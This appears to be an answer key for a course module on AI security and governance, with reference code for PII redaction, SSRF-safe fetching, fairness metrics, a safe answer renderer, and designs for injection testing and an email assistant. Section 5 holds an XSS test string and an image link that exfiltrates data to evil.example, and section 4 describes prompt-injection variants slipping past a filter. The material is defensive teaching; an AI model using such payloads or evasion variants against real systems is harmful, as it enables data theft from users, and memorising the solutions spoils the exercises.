# Solutions — Module 16: AI Security, Responsible AI and Governance

## 1. Reversible redaction of personal data

*Coding challenge*

**Reference solution**

```python
import re

PATTERNS = [
    ("EMAIL", r"[A-Za-z0-9._%+-]+@[A-Za-z0-9-]+(?:\.[A-Za-z0-9-]+)+"),
    ("IBAN", r"\b[A-Z]{2}\d{2}(?: ?[A-Z0-9]){11,30}\b"),
    ("PHONE", r"\+\d(?:[ -]?\d){7,14}(?!\d)"),
]
TOKEN = re.compile(r"\[(EMAIL|IBAN|PHONE)_(\d+)\]")


def redact(text):
    text = TOKEN.sub(r"(\1_\2)", text)
    mapping, known, counters = {}, {}, {}

    def replacer(kind):
        def replace(match):
            value = match.group()
            if (kind, value) not in known:
                counters[kind] = counters.get(kind, 0) + 1
                token = f"[{kind}_{counters[kind]}]"
                known[(kind, value)] = token
                mapping[token] = value
            return known[(kind, value)]
        return replace

    for kind, pattern in PATTERNS:
        text = re.sub(pattern, replacer(kind), text)
    return text, mapping


def restore(text, mapping):
    return TOKEN.sub(lambda m: mapping.get(m.group(), m.group()), text)
```

**Explanation**

The model sees only tokens and can still use them in its answer, while the mapping stays in your system. Notice that the name "Sam" remains: patterns find structured identifiers only. Names need a recognition model, which makes errors, so redaction reduces exposure but is not anonymisation.

## 2. Safe URL fetch policy

*Coding challenge*

**Reference solution**

```python
import ipaddress
from urllib.parse import urljoin, urlsplit


def _blocked(address):
    ip = ipaddress.ip_address(address)
    if isinstance(ip, ipaddress.IPv6Address) and ip.ipv4_mapped:
        ip = ip.ipv4_mapped
    return not ip.is_global or ip.is_multicast


def check_url(url, resolve, allow_hosts=None):
    parts = urlsplit(url)
    if parts.scheme not in ("http", "https"):
        return False, "scheme not allowed"
    if parts.username or parts.password:
        return False, "credentials in url"
    host = (parts.hostname or "").rstrip(".").lower()
    if not host:
        return False, "missing host"
    if allow_hosts is not None and not any(host == h or host.endswith("." + h) for h in allow_hosts):
        return False, "host not on allow-list"
    addresses = resolve(host)
    if not addresses:
        return False, "unresolvable"
    for address in addresses:
        if _blocked(address):
            return False, f"blocked address {address}"
    return True, "ok"


def fetch(url, get, resolve, max_redirects=3, allow_hosts=None):
    for _ in range(max_redirects + 1):
        ok, reason = check_url(url, resolve, allow_hosts)
        if not ok:
            return False, reason
        kind, value = get(url)
        if kind == "ok":
            return True, value
        url = urljoin(url, value)
    return False, "too many redirects"
```

**Explanation**

A model can be told to fetch any address, so the tool must decide. Checking each redirect closes the most common bypass. One gap remains: the name could resolve differently between the check and the request (DNS rebinding), so a real client should connect to the checked address, and network rules should block internal ranges as a second layer.

## 3. Fairness report

*Coding challenge*

**Reference solution**

```python
def _rate(values):
    values = list(values)
    return sum(values) / len(values) if values else None


def _gap(values):
    values = [v for v in values if v is not None]
    return round(max(values) - min(values), 3) if len(values) >= 2 else None


def fairness(rows, min_n=30):
    groups = {}
    for row in rows:
        groups.setdefault(row["group"], []).append(row)
    raw = {
        name: {
            "n": len(items),
            "selection_rate": _rate(r["decision"] for r in items),
            "tpr": _rate(r["decision"] for r in items if r["label"] == 1),
            "fpr": _rate(r["decision"] for r in items if r["label"] == 0),
        }
        for name, items in groups.items()
    }
    large = [m for m in raw.values() if m["n"] >= min_n]
    rates = [m["selection_rate"] for m in large]
    ratio = round(min(rates) / max(rates), 3) if len(rates) >= 2 and max(rates) > 0 else None
    tidy = lambda v: round(v, 3) if isinstance(v, float) else v
    return {
        "groups": {name: {k: tidy(v) for k, v in m.items()} for name, m in raw.items()},
        "impact_ratio": ratio,
        "tpr_gap": _gap(m["tpr"] for m in large),
        "fpr_gap": _gap(m["fpr"] for m in large),
        "small_groups": sorted(name for name, m in raw.items() if m["n"] < min_n),
    }
```

**Explanation**

In the demo, qualified people in the south are approved in 60% of cases and in the north in 90%. The gap in the true positive rate shows this directly, while the selection rate mixes qualification and treatment. A number is the beginning of the investigation: check labels, data quality and process before choosing a correction.

## 4. What gets through the filter?

*Output prediction*

**Output**

```text
obvious         blocked
spaced          passes
other words     passes
other language  passes
encoded         passes
harmless        blocked
attacks passed: 4 of 5
```

**Explanation**

Four of five attacks pass, and the only harmless question is blocked. Pattern filters have a high false negative rate because language has unlimited variations, and they annoy legitimate users. Use them as a cheap signal for monitoring and rely on limits outside the model.

## 5. The answer renderer

*Debugging exercise*

**Reference solution**

```python
import html
import re
from urllib.parse import urlsplit

ALLOWED_HOSTS = {"docs.company.example"}
LINK = re.compile(r"(!?)\[([^\]]*)\]\(([^)\s]*)\)")


def _safe(url):
    parts = urlsplit(url)
    return parts.scheme == "https" and parts.hostname in ALLOWED_HOSTS and not parts.query


def render(answer):
    out, position = [], 0
    for match in LINK.finditer(answer):
        out.append(html.escape(answer[position:match.start()]))
        image, label, url = match.groups()
        if image or not _safe(url):
            out.append(html.escape(label))
        else:
            out.append(f'<a href="{html.escape(url)}" rel="noopener noreferrer">{html.escape(label)}</a>')
        position = match.end()
    out.append(html.escape(answer[position:]))
    return re.sub(r"\*\*(.+?)\*\*", r"<b>\1</b>", "".join(out))


if __name__ == "__main__":
    print(render("**Hi** <script>alert(1)</script> ![x](https://evil.example/?d=secret)"))
    print(render("See [policy](https://docs.company.example/leave) or [this](https://evil.example/?d=secret)"))
```

**Output of the corrected program**

```text
<b>Hi</b> &lt;script&gt;alert(1)&lt;/script&gt; x
See <a href="https://docs.company.example/leave" rel="noopener noreferrer">policy</a> or this
```

**Explanation**

1. Nothing is escaped, so HTML from the model runs in the browser. 2. Images load automatically from any host and can carry data in the address. 3. Links accept `javascript:` and any host. 4. Values are inserted into attributes without escaping. The fix escapes all text, removes images and allows links only to known hosts without query parameters. Add a content security policy in the browser as a second layer.

## 6. Attack regression suite

*Implementation task*

**Model answer**

Define success by effect and not by wording: a canary value appears in the output, a forbidden tool was executed, a document of another tenant is in the context, or more than the allowed tokens were used. Separate two kinds of results. Structural checks, such as tenant isolation and tool permissions, must pass 100%, because they are code. Behavioural checks, such as following an injected tone change, are rates with a threshold and a trend. Include variations in language, encoding and position. Add ten harmless inputs that sound suspicious, to measure over-refusal. Store no real secrets in tests; use canaries. Every incident and red-team finding becomes a new case.

**Explanation**

The split between structural and behavioural results prevents both false alarms and false comfort.

## 7. CV screening under review

*Scenario*

**Model answer**

Immediately: stop automatic rejection, because the system affects people's opportunities and shows measurable unequal treatment; tell legal and data protection, keep the evidence, and check whether recent rejections should be reviewed by people. A prompt change is no sufficient fix: it may hide the difference in one test and leave it in others. Redesign: use the model to extract job-relevant facts with quotes, not to score a person; let a transparent rule or a trained recruiter decide with defined criteria; remove name and other unnecessary characteristics before processing; measure with paired tests and real outcome data per group before release and continuously; let recruiters see samples of those not selected. Governance: classify the system as high risk, complete an impact assessment, document data, evaluation and limits, name an owner, define meaningful human oversight, inform applicants and offer a way to contest. In many jurisdictions recruitment systems have special legal duties, so specialists must check the concrete obligations. If the system cannot show a benefit without harm, do not use it.

**Explanation**

The problem is the decision design, automatic rejection by an opaque score, more than the wording of the prompt.

## 8. Secure design for an email assistant

*Design decision*

**Model answer**

Component 1, the reader, processes one email or attachment in an isolated context without tools and returns a structured object: sender, type, facts, dates, requested actions, each with a quote. Free text from it is marked as untrusted. Component 2, the assistant, works with these objects and the user's instruction, and may propose actions through typed tools: create a draft, propose an event. It has no send tool and no web access. Component 3, the policy, checks each action: drafts only to participants of the thread or contacts, events only in the user's calendar without external invitations, and sending or inviting only after the user has seen recipients and full text. Rendering: no remote images, links only as visible text with full address. Data: tokens for the mailbox are kept on the server with minimal scopes, content is stored briefly and encrypted, and logs contain metadata only. Tests: 40 malicious emails, including hidden text, forwarded chains, calendar files and attachments, with success defined as any action or outbound request without user intent. Remaining risk: a manipulated summary; reduce it by showing the original beside it.

**Explanation**

The design breaks the combination of private data, untrusted content and outbound communication in every single context.
